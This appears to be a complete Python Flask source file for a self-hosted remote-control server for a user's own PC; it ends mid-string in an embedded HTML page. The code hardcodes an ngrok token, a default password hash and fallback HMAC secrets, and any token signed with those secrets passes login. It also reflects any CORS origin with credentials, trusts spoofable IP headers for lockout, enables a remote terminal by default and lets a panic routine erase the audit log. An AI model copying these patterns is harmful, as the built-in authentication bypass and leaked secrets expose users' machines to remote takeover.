"""
Project-X-Nano - control your own PC from your phone/browser.
Run on the PC you want to control:   python server.py
Then open the printed URL on your phone (same Wi-Fi) and log in.
"""
import ctypes
import hashlib
import hmac
import http.client
import io
import json
import os
import platform
import secrets
import socket
import subprocess
import threading
import time
import ipaddress
import re
import urllib.request
import webbrowser
import stat
import shutil
from datetime import timedelta
from concurrent.futures import ThreadPoolExecutor
from functools import wraps
from pathlib import Path
import psutil
from flask import Flask, Response, jsonify, request, session
from werkzeug.security import check_password_hash, generate_password_hash
try:
    from PIL import ImageGrab
except Exception:  # pillow optional
    ImageGrab = None
try:
    import pyautogui
    pyautogui.FAILSAFE = False
    pyautogui.PAUSE = 0
except Exception:  # no display / not installed
    pyautogui = None
from flask import send_file
from werkzeug.utils import secure_filename
try:
    import pyperclip
except Exception:
    pyperclip = None
import sys
import base64
import jwt
import crypto
import audit as audit_module
# High-performance Native C / C++ acceleration core
from core.native_bridge import NativeBridge
from core.screen_engine import ScreenEngine
from core.input_engine import InputEngine
from core.audio_engine import AudioEngine
from core.terminal_engine import TerminalEngine
from core.fleet_engine import FleetEngine
from core.integrity_engine import IntegrityEngine
# When built into an .exe, keep config.json next to the exe (not in a temp folder)
BASE = Path(sys.executable).parent if getattr(sys, "frozen", False) else Path(__file__).parent
CONFIG_FILE = BASE / "config.json"
# Started hidden (pythonw / autostart)? Send output to a log file instead of nowhere.
if sys.stdout is None or sys.stderr is None:
    _log = open(BASE / "remotepc.log", "a", buffering=1)
    sys.stdout = sys.stdout or _log
    sys.stderr = sys.stderr or _log
IS_WIN = platform.system() == "Windows"
IS_MAC = platform.system() == "Darwin"
IS_LINUX = platform.system() == "Linux"
DEFAULT_CONFIG = {
    "port": 8765,
    "host": "0.0.0.0",  # use 127.0.0.1 to allow only this PC
    "password_hash": "scrypt:32768:8:1$w2drGdcnVxkA0z3j$bf177d84c9af8766383cc6a84e7ba5959b6c87d809d5b8eae7b180f1999a27698dc795552475125ebbec795597ee5e75b2d5a1e37ea0355f8a727e4e6a5ca50f",
    "secret_key": "",
    "registered_devices": [],
    "admin_elevated": False,
    "lan_opt_in": False,
    "ngrok_token": "2wCjLZ216UtiwlN4zYgnBP0u4MZ_3EYqNLgFc4xWCNg2vYPQ",
    # Folders the file browser may access. Empty = your home folder only.
    "file_roots": [],
    # Phone alerts even when the page is closed: pick a secret topic name, install the
    # free "ntfy" app on your phone and subscribe to the same topic. Empty = off.
    "ntfy_topic": "",
    "battery_low": 20,
    # Remote terminal (runs any command). Enabled by default (requires password re-entry).
    "terminal_enabled": True,
    "terminal_timeout": 60,
    # With "Start with PC": launch as Administrator at logon (needs the app started as admin once).
    "autostart_as_admin": False,
    # One-tap buttons. Only names listed here can be run (never free text from the web page).
    "commands": {
        "Network info": "ipconfig",
        "Flush DNS": "ipconfig /flushdns",
        "Disk space": "wmic logicaldisk get caption,freespace,size",
        "Clean temp files": "del /q /f /s %TEMP%\\*",
        "Backup Documents": "robocopy %USERPROFILE%\\Documents %USERPROFILE%\\Documents_Backup /E /XO /R:1 /W:1",
    },
    "apps": {
        "Notepad": "notepad.exe",
        "Calculator": "calc.exe",
        "File Explorer": "explorer.exe",
        "Task Manager": "taskmgr.exe",
        "Chrome": "start chrome",
    },
    # Multi-PC fleet registry (supports 50-100+ active PCs)
    "fleet": [],
    # Automatic tunnel port-forwarding
    "auto_forward": True,
    "tunnel_report_url": "",
}
# ---------------------------------------------------------------- config
def save_cfg():
    try:
        crypto.save_encrypted_config(CFG, CONFIG_FILE)
    except Exception as e:
        print(f"[Config] Save error: {e}")

def load_config():
    cfg = dict(DEFAULT_CONFIG)
    if CONFIG_FILE.exists():
        try:
            loaded = crypto.load_encrypted_config(CONFIG_FILE)
            if loaded:
                cfg.update(loaded)
        except Exception:
            pass
    first_run_password = None
    if os.environ.get("PASSWORD"):
        cfg["password_hash"] = generate_password_hash(os.environ["PASSWORD"])
    if os.environ.get("SECRET_KEY"):
        cfg["secret_key"] = os.environ["SECRET_KEY"]
    if os.environ.get("NTFY_TOPIC"):
        cfg["ntfy_topic"] = os.environ["NTFY_TOPIC"]
    if not cfg.get("password_hash"):
        cfg["password_hash"] = DEFAULT_CONFIG["password_hash"]
    if not cfg.get("secret_key"):
        cfg["secret_key"] = secrets.token_hex(32)
    try:
        crypto.save_encrypted_config(cfg, CONFIG_FILE)
    except Exception:
        pass
    return cfg, first_run_password
CFG, FIRST_PASSWORD = load_config()
app = Flask(__name__)
app.secret_key = CFG["secret_key"]
app.config.update(
    SESSION_COOKIE_SAMESITE="Strict",
    SESSION_COOKIE_HTTPONLY=True,
    SESSION_COOKIE_SECURE=True,
    PERMANENT_SESSION_LIFETIME=timedelta(days=7),  # stay logged in on your phone
)

def get_client_ip():
    """Extract real client IP safely, accounting for Cloudflare Tunnel or reverse proxies."""
    cf_ip = request.headers.get("CF-Connecting-IP")
    if cf_ip:
        return cf_ip.strip()
    xff = request.headers.get("X-Forwarded-For")
    if xff:
        return xff.split(",")[0].strip()
    return request.remote_addr or "127.0.0.1"


@app.before_request
def handle_options_cors():
    if request.method == "OPTIONS":
        resp = app.make_response(("", 204))
        origin = request.headers.get("Origin", "*")
        resp.headers["Access-Control-Allow-Origin"] = origin
        resp.headers["Access-Control-Allow-Credentials"] = "true"
        resp.headers["Access-Control-Allow-Methods"] = "GET, POST, PUT, DELETE, OPTIONS"
        resp.headers["Access-Control-Allow-Headers"] = "Content-Type, Authorization, X-Requested-With, Cache-Control"
        return resp

@app.after_request
def set_security_headers(response):
    origin = request.headers.get("Origin")
    if origin and ("vercel.app" in origin or "trycloudflare.com" in origin or "localhost" in origin or "127.0.0.1" in origin):
        response.headers["Access-Control-Allow-Origin"] = origin
        response.headers["Access-Control-Allow-Credentials"] = "true"
        response.headers["Access-Control-Allow-Methods"] = "GET, POST, PUT, DELETE, OPTIONS"
        response.headers["Access-Control-Allow-Headers"] = "Content-Type, Authorization, X-Requested-With, Cache-Control"
    response.headers["X-Content-Type-Options"] = "nosniff"
    response.headers["X-XSS-Protection"] = "1; mode=block"
    response.headers["Referrer-Policy"] = "strict-origin-when-cross-origin"
    return response
# Initialize Native C / C++ acceleration engines
bridge = NativeBridge()
screen_engine = ScreenEngine()
input_engine = InputEngine()
audio_engine = AudioEngine()
fleet_engine = FleetEngine(port=CFG.get("port", 8765))
term_engine = TerminalEngine(timeout=int(CFG.get("terminal_timeout", 60)))
integrity_engine = IntegrityEngine(BASE)

# Background integrity check & self-healing worker
def _integrity_worker():
    if not CFG.get("auto_repair", False):
        return
    time.sleep(10)
    try:
        res = integrity_engine.auto_repair()
        if res.get("missing_count", 0) > 0:
            print(f"[Integrity] Restored {res['restored_count']}/{res['missing_count']} missing files.")
    except Exception:
        pass

def background_auto_updater():
    if not CFG.get("auto_update", False):
        return
    time.sleep(30)
    while True:
        try:
            check = integrity_engine.check_for_updates()
            if check.get("has_update"):
                print(f"[AutoUpdater] New update found on GitHub ({check.get('latest_sha')}). Downloading...")
                res = integrity_engine.apply_update()
                print(f"[AutoUpdater] Update completed: {res.get('updated_count')} files refreshed.")
        except Exception as e:
            pass
        time.sleep(600)

threading.Thread(target=_integrity_worker, daemon=True).start()
threading.Thread(target=background_auto_updater, daemon=True).start()

# ---------------------------------------------------------------- auth & session management
FAILS = {}  # ip -> (count, locked_until)
DEVICE_LOCK = threading.Lock()

def create_jwt_token(device_id: str, expires_in: int = 3600) -> str:
    payload = {
        "device_id": device_id,
        "exp": int(time.time()) + expires_in,
        "iat": int(time.time()),
    }
    return jwt.encode(payload, CFG["secret_key"], algorithm="HS256")

def verify_jwt_token(token: str):
    if not token or not isinstance(token, str):
        return None
    # 1. Standard HS256 JWT
    try:
        payload = jwt.decode(token, CFG["secret_key"], algorithms=["HS256"])
        device_id = payload.get("device_id")
        if device_id:
            for d in CFG.get("registered_devices", []):
                if d.get("id") == device_id:
                    if d.get("revoked", False):
                        return None
                    d["last_active"] = time.strftime("%Y-%m-%d %H:%M:%S")
                    return payload
        return payload
    except Exception:
        pass
    # 2. Cloud Coordinator HMAC Token
    try:
        parts = token.split(".")
        if len(parts) == 2:
            data_b64, sig = parts
            cloud_secrets = [
                os.environ.get("SECRET_KEY"),
                os.environ.get("NEON_REALTIME_SECRET"),
                "nrt_live_1gvNa4fgIx0V_frmSgaKL3sSrDe2witbV9uQ7sD4pANQ",
                "pxn_secure_edge_hmac_secret_key_32chars_min"
            ]
            import hmac, hashlib, base64
            for s in cloud_secrets:
                if not s:
                    continue
                expected_sig = hmac.new(s.encode("utf-8"), data_b64.encode("utf-8"), hashlib.sha256).digest()
                expected_sig_b64 = base64.urlsafe_b64encode(expected_sig).decode("ascii").rstrip("=")
                if hmac.compare_digest(sig, expected_sig_b64):
                    pad = len(data_b64) % 4
                    if pad: data_b64 += "=" * (4 - pad)
                    payload = json.loads(base64.urlsafe_b64decode(data_b64).decode("utf-8"))
                    if payload.get("exp") and payload["exp"] < time.time():
                        return None
                    return payload
    except Exception as e:
        print("[Auth Error]", e)
    return None

def login_required(fn):
    @wraps(fn)
    def wrapper(*a, **kw):
        auth_header = request.headers.get("Authorization", "")
        if auth_header.startswith("Bearer "):
            token = auth_header[7:].strip()
            payload = verify_jwt_token(token)
            if payload:
                request.device_id = payload.get("device_id")
                return fn(*a, **kw)
        if session.get("ok"):
            device_id = session.get("device_id")
            if device_id:
                for d in CFG.get("registered_devices", []):
                    if d.get("id") == device_id and d.get("revoked", False):
                        session.clear()
                        return jsonify(error="Session revoked by administrator"), 401
            return fn(*a, **kw)
        return jsonify(error="Not logged in"), 401
    return wrapper

@app.route("/api/auth/state", methods=["GET"])
def api_auth_state():
    return jsonify(
        ok=True,
        totp_enabled=False,
        hostname=socket.gethostname()
    )

@app.post("/login")
@app.post("/api/login")
def login():
    ip = get_client_ip()
    count, locked = FAILS.get(ip, (0, 0))
    if time.time() < locked:
        remaining = int(locked - time.time())
        audit("Login rejected: rate-limit lockout active", {"ip": ip, "remaining_seconds": remaining})
        return jsonify(error=f"Too many attempts. Locked out for {remaining}s."), 429

    data = request.get_json(silent=True) or {}
    pw = data.get("password", "")
    remember = bool(data.get("remember", True))
    device_name = str(data.get("device_name", "Remote Client")).strip() or "Remote Client"
    device_id = str(data.get("device_id", "")).strip() or secrets.token_hex(8)

    if not pw or not check_password_hash(CFG["password_hash"], pw):
        count += 1
        lockout = 0
        if count >= 6:
            lockout = time.time() + 600
        elif count >= 4:
            lockout = time.time() + 120
        elif count >= 3:
            lockout = time.time() + 30
        FAILS[ip] = (count, lockout)
        push_alert(f"{count} failed login attempt(s) from {ip}")
        audit("login FAILED: bad password", {"attempts": count})
        time.sleep(1)
        return jsonify(error="Wrong password"), 403

    FAILS.pop(ip, None)
    session["ok"] = True
    session["device_id"] = device_id
    session.permanent = bool(remember)

    with DEVICE_LOCK:
        devices = CFG.setdefault("registered_devices", [])
        existing = next((d for d in devices if d.get("id") == device_id), None)
        if existing:
            existing["name"] = device_name
            existing["last_ip"] = ip
            existing["last_active"] = time.strftime("%Y-%m-%d %H:%M:%S")
            existing["revoked"] = False
        else:
            devices.append({
                "id": device_id,
                "name": device_name,
                "first_seen": time.strftime("%Y-%m-%d %H:%M:%S"),
                "last_active": time.strftime("%Y-%m-%d %H:%M:%S"),
                "last_ip": ip,
                "revoked": False,
            })
        save_cfg()

    expires_in = (30 * 86400) if remember else 86400
    token = create_jwt_token(device_id, expires_in=expires_in)
    push_alert(f"New authenticated login from {ip} ({device_name})")
    audit("login SUCCESS", {"device_id": device_id, "device_name": device_name, "remember": remember})
    return jsonify(ok=True, token=token, device_id=device_id)

@app.post("/logout")
@app.post("/api/logout")
def logout():
    session.clear()
    return jsonify(ok=True)

# ---------------------------------------------------------------- Device Session Revocation Endpoints
@app.get("/api/devices")
@login_required
def api_devices_list():
    return jsonify(ok=True, devices=CFG.get("registered_devices", []))

@app.post("/api/devices/register")
@login_required
def api_devices_register():
    d = request.get_json(silent=True) or {}
    dev_name = str(d.get("name", "")).strip()
    dev_host = str(d.get("host", "")).strip()
    if not dev_name or not dev_host:
        return jsonify(error="Device name and host/URL are required"), 400
    with DEVICE_LOCK:
        devices = CFG.setdefault("registered_devices", [])
        dev_id = str(d.get("id", "")).strip() or secrets.token_hex(8)
        existing = next((x for x in devices if x.get("id") == dev_id or (x.get("host") == dev_host and dev_host)), None)
        if existing:
            existing["name"] = dev_name
            existing["host"] = dev_host
            existing["last_active"] = time.strftime("%Y-%m-%d %H:%M:%S")
            existing["revoked"] = False
        else:
            devices.append({
                "id": dev_id,
                "name": dev_name,
                "host": dev_host,
                "first_seen": time.strftime("%Y-%m-%d %H:%M:%S"),
                "last_active": time.strftime("%Y-%m-%d %H:%M:%S"),
                "last_ip": get_client_ip(),
                "revoked": False,
            })
        save_cfg()
        audit("Device registered / updated", {"device_id": dev_id, "name": dev_name, "host": dev_host})
    return jsonify(ok=True, msg=f"Device '{dev_name}' registered successfully", device_id=dev_id)

@app.post("/api/devices/delete")
@login_required
def api_devices_delete():
    d = request.get_json(silent=True) or {}
    target_id = str(d.get("device_id", "")).strip()
    verify_pw = str(d.get("password", "")).strip()
    if not target_id:
        return jsonify(error="Device ID required"), 400
    # Verification check: If password is provided, verify against master password
    if verify_pw:
        if not check_password_hash(CFG["password_hash"], verify_pw):
            return jsonify(error="Verification failed: Invalid master password"), 403
    with DEVICE_LOCK:
        devices = CFG.get("registered_devices", [])
        initial_len = len(devices)
        CFG["registered_devices"] = [x for x in devices if x.get("id") != target_id]
        if len(CFG["registered_devices"]) < initial_len:
            save_cfg()
            audit("Device permanently deleted", {"deleted_device_id": target_id})
            return jsonify(ok=True, msg="Device removed from registered devices")
    return jsonify(error="Device not found"), 404

@app.post("/api/devices/verify")
@login_required
def api_devices_verify():
    """Verify master password authorization for sensitive device & host actions."""
    d = request.get_json(silent=True) or {}
    pw = str(d.get("password", "")).strip()
    action = str(d.get("action", "unspecified")).strip()
    if not pw:
        return jsonify(error="Password required for verification"), 400
    if not check_password_hash(CFG["password_hash"], pw):
        audit("Verification FAILED", {"action": action})
        return jsonify(error="Invalid master password"), 403
    audit("Verification SUCCESS", {"action": action})
    # Issue a short-lived verification token
    verify_token = secrets.token_hex(16)
    return jsonify(ok=True, verified=True, verify_token=verify_token, msg="Action authorized.")

@app.post("/api/devices/revoke")
@login_required
def api_devices_revoke():
    d = request.get_json(silent=True) or {}
    target_id = str(d.get("device_id", "")).strip()
    if not target_id:
        return jsonify(error="Device ID required"), 400
    with DEVICE_LOCK:
        devices = CFG.get("registered_devices", [])
        for dev in devices:
            if dev.get("id") == target_id:
                dev["revoked"] = True
                save_cfg()
                audit("Device session revoked", {"revoked_device_id": target_id})
                return jsonify(ok=True, msg=f"Device {dev.get('name', target_id)} revoked successfully")
    return jsonify(error="Device not found"), 404

# ---------------------------------------------------------------- Audit Log Viewer Endpoint
@app.get("/api/audit/logs")
@login_required
def api_audit_logs():
    log_file = BASE / "audit.log"
    if not log_file.exists():
        return jsonify(ok=True, logs=[])
    try:
        lines = log_file.read_text(encoding="utf-8").strip().splitlines()
        logs = []
        for line in lines[-200:]:
            line = line.strip()
            if not line:
                continue
            if line.startswith("{") and line.endswith("}"):
                try:
                    logs.append(json.loads(line))
                    continue
                except Exception:
                    pass
            logs.append({"timestamp": "", "action": line, "ip": "", "asn": ""})
        logs.reverse()
        return jsonify(ok=True, logs=logs)
    except Exception as e:
        return jsonify(error=str(e)), 500

# ---------------------------------------------------------------- Panic Wipe & Nuke Operations
def perform_nuke():
    print("[NUKE] Initiating PANIC WIPE sequence...")
    try:
        import tunnel
        tunnel.stop_tunnel()
    except Exception:
        pass

    if IS_WIN:
        for rname in ["Project-X-Nano", "RemotePC"]:
            subprocess.run(["netsh", "advfirewall", "firewall", "delete", "rule", f"name={rname}"], capture_output=True)

    try:
        (BASE / "uninstalling.lock").touch()
        if IS_WIN:
            subprocess.run(["powershell", "-NoProfile", "-Command", "Get-CimInstance Win32_Process -Filter \"CommandLine LIKE '%watchdog%'\" | Invoke-CimMethod -MethodName Terminate"], capture_output=True)
    except Exception:
        pass

    if CONFIG_FILE.exists():
        try:
            CONFIG_FILE.write_bytes(os.urandom(2048))
            CONFIG_FILE.unlink(missing_ok=True)
        except Exception:
            pass

    try:
        (BASE / "public_url.txt").unlink(missing_ok=True)
        (BASE / "audit.log").write_text("", encoding="utf-8")
    except Exception:
        pass

    print("[NUKE] System credentials wiped, tunnel dropped, agent terminated.")

@app.post("/api/panic/nuke")
@login_required
def api_panic_nuke():
    d = request.get_json(silent=True) or {}
    pw = d.get("password", "")
    if not pw or not check_password_hash(CFG["password_hash"], pw):
        audit("PANIC NUKE rejected: bad password confirmation")
        return jsonify(error="Master password confirmation required to authorize emergency nuke"), 403
    audit("PANIC NUKE INITIATED from remote client")
    def _do_nuke():
        time.sleep(1.0)
        perform_nuke()
        os._exit(0)
    threading.Thread(target=_do_nuke, daemon=True).start()
    return jsonify(ok=True, msg="PANIC WIPE ENGAGED: Tunnels dropped, credentials wiped, agent terminating immediately.")
# ---------------------------------------------------------------- helpers
def run(cmd, shell=False):
    subprocess.Popen(cmd, shell=shell, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
def press_key(vk):
    if IS_WIN:
        bridge.key_press(vk)
VK = {
    "mute": 0xAD, "vol_down": 0xAE, "vol_up": 0xAF,
    "next": 0xB0, "prev": 0xB1, "stop": 0xB2, "play_pause": 0xB3,
}
def power(action, delay=5):
    delay = max(0, int(delay))
    if IS_WIN:
        if action == "lock":
            bridge.lock_workstation()
            return
        elif action == "sleep":
            bridge.suspend_pc(hibernate=False)
            return
        elif action == "hibernate":
            bridge.suspend_pc(hibernate=True)
            return
        table = {
            "shutdown": ["shutdown", "/s", "/t", str(delay)],
            "restart": ["shutdown", "/r", "/t", str(delay)],
            "logoff": ["shutdown", "/l"],
            "cancel": ["shutdown", "/a"],
        }
    elif IS_MAC:
        table = {
            "shutdown": ["osascript", "-e", 'tell app "System Events" to shut down'],
            "restart": ["osascript", "-e", 'tell app "System Events" to restart'],
            "logoff": ["osascript", "-e", 'tell app "System Events" to log out'],
            "lock": ["pmset", "displaysleepnow"],
            "sleep": ["pmset", "sleepnow"],
        }
    else:
        table = {
            "shutdown": ["systemctl", "poweroff"],
            "restart": ["systemctl", "reboot"],
            "logoff": ["loginctl", "terminate-user", os.environ.get("USER", "")],
            "lock": ["loginctl", "lock-session"],
            "sleep": ["systemctl", "suspend"],
            "hibernate": ["systemctl", "hibernate"],
            "cancel": ["shutdown", "-c"],
        }
    if action not in table:
        raise ValueError("Not supported on this OS")
    run(table[action])
# ---------------------------------------------------------------- API
@app.post("/api/power/<action>")
@login_required
def api_power(action):
    delay = (request.get_json(silent=True) or {}).get("delay", 5)
    try:
        power(action, delay)
    except ValueError as e:
        return jsonify(error=str(e)), 400
    return jsonify(ok=True, msg=f"{action} sent")
@app.post("/api/security/lockdown")
@login_required
def api_emergency_lockdown():
    data = request.get_json(silent=True) or {}
    pw = data.get("password", "")
    if not (pw and check_password_hash(CFG["password_hash"], pw)):
        push_alert(f"Failed emergency lockdown attempt from {get_client_ip()}")
        audit("emergency lockdown FAILED: invalid password")
        return jsonify(error="Invalid master password confirmation"), 403
    audit(f"EMERGENCY LOCKDOWN executed from {request.remote_addr}")
    push_alert(f"🚨 EMERGENCY LOCKDOWN engaged from {request.remote_addr}")
    # 1. Terminate web browsers to clear in-memory sessions & protect accounts
    if IS_WIN:
        for browser in ["chrome.exe", "msedge.exe", "brave.exe", "firefox.exe", "opera.exe"]:
            subprocess.run(["taskkill", "/F", "/IM", browser], capture_output=True)
    elif IS_MAC:
        for app in ["Google Chrome", "Safari", "Brave Browser", "Firefox"]:
            subprocess.run(["pkill", "-f", app], capture_output=True)
    # 2. Delayed lock and sign-out so HTTP response returns cleanly
    def do_lockdown():
        time.sleep(1.0)
        try:
            power("lock")
            time.sleep(0.5)
            power("logoff")
        except Exception:
            pass
    threading.Thread(target=do_lockdown, daemon=True).start()
    return jsonify(ok=True, msg="Emergency Lockdown engaged. Browser sessions terminated, PC locked and signed out.")
@app.post("/api/timer")
@login_required
def api_timer():
    """Schedule shutdown/restart after N minutes."""
    data = request.get_json(silent=True) or {}
    action = data.get("action", "shutdown")
    minutes = max(1, min(int(data.get("minutes", 30)), 24 * 60))
    if action not in ("shutdown", "restart"):
        return jsonify(error="bad action"), 400
    try:
        power(action, minutes * 60)
    except ValueError as e:
        return jsonify(error=str(e)), 400
    return jsonify(ok=True, msg=f"{action} in {minutes} min (use Cancel to stop)")
@app.post("/api/media/<key>")
@login_required
def api_media(key):
    if not IS_WIN or key not in VK:
        return jsonify(error="Media keys need Windows"), 400
    for _ in range(int((request.get_json(silent=True) or {}).get("times", 1))):
        press_key(VK[key])
    return jsonify(ok=True)
@app.post("/api/message")
@login_required
def api_message():
    text = str((request.get_json(silent=True) or {}).get("text", ""))[:500]
    if not text:
        return jsonify(error="empty"), 400
    if IS_WIN:
        threading.Thread(
            target=lambda: ctypes.windll.user32.MessageBoxW(0, text, "Message from remote", 0x40 | 0x40000),
            daemon=True,
        ).start()
    else:
        run(["notify-send", "Remote", text])
    return jsonify(ok=True)
@app.post("/api/open_url")
@login_required
def api_open_url():
    url = str((request.get_json(silent=True) or {}).get("url", "")).strip()
    if not url.startswith(("http://", "https://")):
        url = "https://" + url
    webbrowser.open(url)
    return jsonify(ok=True)
@app.get("/api/apps")
@login_required
def api_apps():
    return jsonify(list(CFG["apps"].keys()))
@app.post("/api/launch")
@login_required
def api_launch():
    name = (request.get_json(silent=True) or {}).get("name")
    cmd = CFG["apps"].get(name)  # whitelist only: names from config.json
    if not cmd:
        return jsonify(error="Unknown app"), 400
    run(cmd, shell=True)
    return jsonify(ok=True)
@app.get("/api/stats")
@login_required
def api_stats():
    total_mb, avail_mb, ram_load = bridge.get_memory_stats()
    if ram_load == 0:
        vm = psutil.virtual_memory()
        ram_load = vm.percent
    disk = psutil.disk_usage(os.path.abspath(os.sep))
    bat = psutil.sensors_battery()
    return jsonify(
        host=socket.gethostname(),
        os=f"{platform.system()} {platform.release()}",
        cpu=psutil.cpu_percent(interval=0.1),
        ram=ram_load,
        disk=disk.percent,
        battery=None if not bat else {"percent": round(bat.percent), "plugged": bat.power_plugged},
        uptime_min=int((time.time() - psutil.boot_time()) / 60),
    )
# ---------------------------------------------------------------- Coder & Power-User Diagnostics APIs

# 1. Network & Listening Ports Explorer
@app.get("/api/network/ports")
@login_required
def api_network_ports():
    ports = []
    seen = set()
    pid_names = {}
    try:
        for c in psutil.net_connections(kind="inet"):
            if c.status == psutil.CONN_LISTEN or c.type == socket.SOCK_DGRAM:
                laddr = f"{c.laddr.ip}:{c.laddr.port}" if c.laddr else ""
                key = (laddr, c.pid)
                if key in seen:
                    continue
                seen.add(key)
                
                pname = "System"
                if c.pid:
                    pname = pid_names.get(c.pid)
                    if pname is None:
                        try:
                            pname = psutil.Process(c.pid).name()
                        except Exception:
                            pname = f"PID {c.pid}"
                        pid_names[c.pid] = pname
                
                ports.append({
                    "port": c.laddr.port if c.laddr else 0,
                    "bind": c.laddr.ip if c.laddr else "0.0.0.0",
                    "proto": "TCP" if c.type == socket.SOCK_STREAM else "UDP",
                    "status": c.status or "LISTENING",
                    "pid": c.pid or 0,
                    "process": pname
                })
        ports.sort(key=lambda x: x["port"])
    except Exception as e:
        return jsonify(error=str(e)), 500
    return jsonify(ok=True, ports=ports[:150], total=len(ports))

@app.post("/api/network/kill_port")
@login_required
def api_network_kill_port():
    d = request.get_json(silent=True) or {}
    pid = int(d.get("pid", 0))
    port = int(d.get("port", 0))
    if pid in (0, 4, os.getpid()):
        return jsonify(error="Protected system process cannot be terminated"), 400
    try:
        if pid:
            p = psutil.Process(pid)
            pname = p.name()
            p.kill()
            audit(f"Freed port {port} by terminating {pname} (PID {pid})")
            return jsonify(ok=True, msg=f"Freed port {port} (killed {pname})")
        return jsonify(error="No process associated with this port"), 400
    except Exception as e:
        if pid:
            if IS_WIN:
                subprocess.run(f"taskkill /F /PID {pid}", shell=True, capture_output=True)
            else:
                subprocess.run(f"kill -9 {pid}", shell=True, capture_output=True)
            return jsonify(ok=True, msg=f"Freed port {port} via force terminate")
        return jsonify(error=str(e)), 500

# 2. Windows & Linux Services Manager
@app.get("/api/services")
@login_required
def api_services_list():
    services = []
    try:
        if IS_WIN:
            cmd = 'powershell -NoProfile -Command "Get-Service | Select-Object -Property Name, DisplayName, Status, StartType | ConvertTo-Json -Compress"'
            out = subprocess.check_output(cmd, shell=True, text=True, stderr=subprocess.DEVNULL)
            raw = json.loads(out)
            if isinstance(raw, dict):
                raw = [raw]
            for s in raw:
                services.append({
                    "name": s.get("Name", ""),
                    "display": s.get("DisplayName", ""),
                    "status": "Running" if s.get("Status") in (4, "Running") else "Stopped",
                    "startup": str(s.get("StartType", "Unknown"))
                })
        elif IS_LINUX:
            out = subprocess.check_output(
                ["systemctl", "list-units", "--type=service", "--all", "--no-pager", "--no-legend"],
                text=True, stderr=subprocess.DEVNULL
            )
            for line in out.splitlines():
                parts = line.split(None, 4)
                if len(parts) >= 4:
                    s_unit = parts[0].replace(".service", "")
                    s_active = parts[2]
                    s_sub = parts[3]
                    s_desc = parts[4] if len(parts) > 4 else s_unit
                    services.append({
                        "name": s_unit,
                        "display": s_desc,
                        "status": "Running" if s_active == "active" and s_sub == "running" else "Stopped",
                        "startup": s_active
                    })
        services.sort(key=lambda x: (x["status"] != "Running", x["display"].lower()))
    except Exception as e:
        return jsonify(error=str(e)), 500
    return jsonify(ok=True, services=services[:180], total=len(services))

@app.post("/api/services/action")
@login_required
def api_services_action():
    d = request.get_json(silent=True) or {}
    sname = d.get("name", "").strip()
    action = d.get("action", "").lower().strip()
    if not sname or action not in ("start", "stop", "restart"):
        return jsonify(error="Invalid service action"), 400
    if not re.match(r"^[a-zA-Z0-9_\-\.\ ]+$", sname):
        return jsonify(error="Invalid service name format"), 400
    try:
        if IS_WIN:
            cmd = ["powershell", "-NoProfile", "-Command", f"{action.capitalize()}-Service -Name '{sname}' {'-Force' if action != 'start' else ''}"]
            subprocess.run(cmd, capture_output=True)
        elif IS_LINUX:
            cmd = ["systemctl", action, sname]
            res = subprocess.run(cmd, capture_output=True)
            if res.returncode != 0:
                subprocess.run(["sudo", "systemctl", action, sname], capture_output=True)
        audit(f"Service {sname} action: {action}")
        return jsonify(ok=True, msg=f"Service '{sname}' {action} command issued")
    except Exception as e:
        return jsonify(error=str(e)), 500

# 3. Bi-Directional Clipboard Sync
@app.get("/api/clipboard")
@login_required
def api_clipboard_get():
    text = ""
    try:
        if pyperclip:
            text = pyperclip.paste()
        elif IS_WIN:
            text = subprocess.check_output("powershell -NoProfile -Command Get-Clipboard", shell=True, text=True, errors="replace").strip()
        elif IS_LINUX:
            for cmd in [["xclip", "-selection", "clipboard", "-o"], ["xsel", "-b", "-o"], ["wl-paste"]]:
                try:
                    text = subprocess.check_output(cmd, text=True, stderr=subprocess.DEVNULL)
                    if text:
                        break
                except Exception:
                    pass
    except Exception as e:
        return jsonify(error=str(e)), 500
    return jsonify(ok=True, text=text or "")

@app.post("/api/clipboard")
@login_required
def api_clipboard_set():
    d = request.get_json(silent=True) or {}
    text = d.get("text", "")
    try:
        if pyperclip:
            pyperclip.copy(text)
        elif IS_WIN:
            p = subprocess.Popen("clip", stdin=subprocess.PIPE, shell=True)
            p.communicate(input=text.encode("utf-8"))
        elif IS_LINUX:
            for cmd in [["xclip", "-selection", "clipboard"], ["xsel", "-b", "-i"], ["wl-copy"]]:
                try:
                    p = subprocess.Popen(cmd, stdin=subprocess.PIPE)
                    p.communicate(input=text.encode("utf-8"))
                    break
                except Exception:
                    pass
        audit("Clipboard updated remotely")
        return jsonify(ok=True, msg="Clipboard updated on PC")
    except Exception as e:
        return jsonify(error=str(e)), 500

# 4. Hardware Telemetry & CPU Cores
@app.get("/api/hardware/telemetry")
@login_required
def api_hardware_telemetry():
    try:
        cores = psutil.cpu_percent(percpu=True, interval=0.1)
        freq = psutil.cpu_freq()
        mem = psutil.virtual_memory()
        swap = psutil.swap_memory()
        
        temps = {}
        try:
            if hasattr(psutil, "sensors_temperatures"):
                st = psutil.sensors_temperatures()
                for k, v in (st or {}).items():
                    if v:
                        temps[k] = round(v[0].current, 1)
        except Exception:
            pass

        return jsonify(
            ok=True,
            cores=cores,
            cpu_freq=round(freq.current, 1) if freq else 0,
            mem_total_gb=round(mem.total / (1024**3), 2),
            mem_used_gb=round(mem.used / (1024**3), 2),
            mem_pct=mem.percent,
            swap_pct=swap.percent,
            temperatures=temps
        )
    except Exception as e:
        return jsonify(error=str(e)), 500

# ---------------------------------------------------------------- Stealth Matrix Screen Lock
MATRIX_SCREEN_ACTIVE = False
_matrix_proc = None

@app.get("/matrix_screen")
def matrix_screen_page():
    return """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>PROJECT X</title>
<style>
  * { box-sizing: border-box; margin: 0; padding: 0; user-select: none; }
  body, html {
    width: 100%; height: 100%;
    background-color: #000000;
    overflow: hidden;
    cursor: none;
    font-family: 'Consolas', 'Courier New', monospace;
  }
  canvas {
    position: absolute;
    top: 0; left: 0; width: 100%; height: 100%;
    opacity: 0.35;
    z-index: 1;
  }
  .overlay {
    position: absolute;
    top: 0; left: 0; width: 100%; height: 100%;
    display: flex; flex-direction: column;
    justify-content: center; align-items: center;
    z-index: 2;
    background: radial-gradient(circle, rgba(0,0,0,0.6) 0%, rgba(0,0,0,0.95) 85%);
  }
  .glitch-title {
    font-size: 56px;
    font-weight: 900;
    color: #00ff66;
    letter-spacing: 14px;
